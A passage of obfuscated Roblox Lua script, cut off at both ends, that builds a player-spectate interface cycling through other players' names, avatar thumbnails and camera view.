omRGB(255, 80, 80)
    end)
    f.connect(Z.MouseLeave, function()
     Z.TextColor3 =
Color3.fr
omRGB(120, 100, 130)
    end)
    f.connect(Z.Activated, function()
     H.stop()
    end)
    P, g, I, U, T, q = b, D, e, n, v, L
   end
   local function b()
    pcall(function()
     w()
     if not P then
      return
     end
     if l then
      if #i == 0 then
       P.Visible = false
       return
      end
     else
      P.Visible = false
      return
     end
     local w = i[X]
     if not w then
      P.Visible = false
      return
     end
     P.Visible = true
     local v = g
     v.Text = w.DisplayName .. "  @" .. w.Name
     v = U
     v.Text = X .. " / " .. #i
     if #i > 1 then
      local g, U = (X - 2) % #i + 1, X
      local e, D = U % #i + 1, i[g]
      U = i[e]
      if T then
       g = T
       g.Text = D and D.DisplayName or ""
      end
      if q then
       v = q
       v.Text = U and U.DisplayName or ""
      end
     else
      if T then
       T.Text = ""
      end
      if q then
       q.Text = ""
      end
     end
     task.spawn(function()
      local g, U = pcall(function()
       local T, q, v = w.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size48x48
       return _:GetUserThumbnailAsync(T, q, v)
      end)
      if g then
       if I then
        if I.Parent then
         I.Image = U
        end
       end
      end
     end)
    end)
   end
   local function w()
    i = {}
    local g, I = ipairs, t[18](_:GetPlayers())
    for _, _ in g(t:Fh(I)) do
     if _ ~= S then
      table.insert(i, _)
     end
    end
   end
   local function t(_)
    local g = R.CurrentCamera
    local I = _ and _.Character and _.Character:FindFirstChildOfClass("Humanoid")
    if g and I then
     pcall(function()
      g.CameraSubject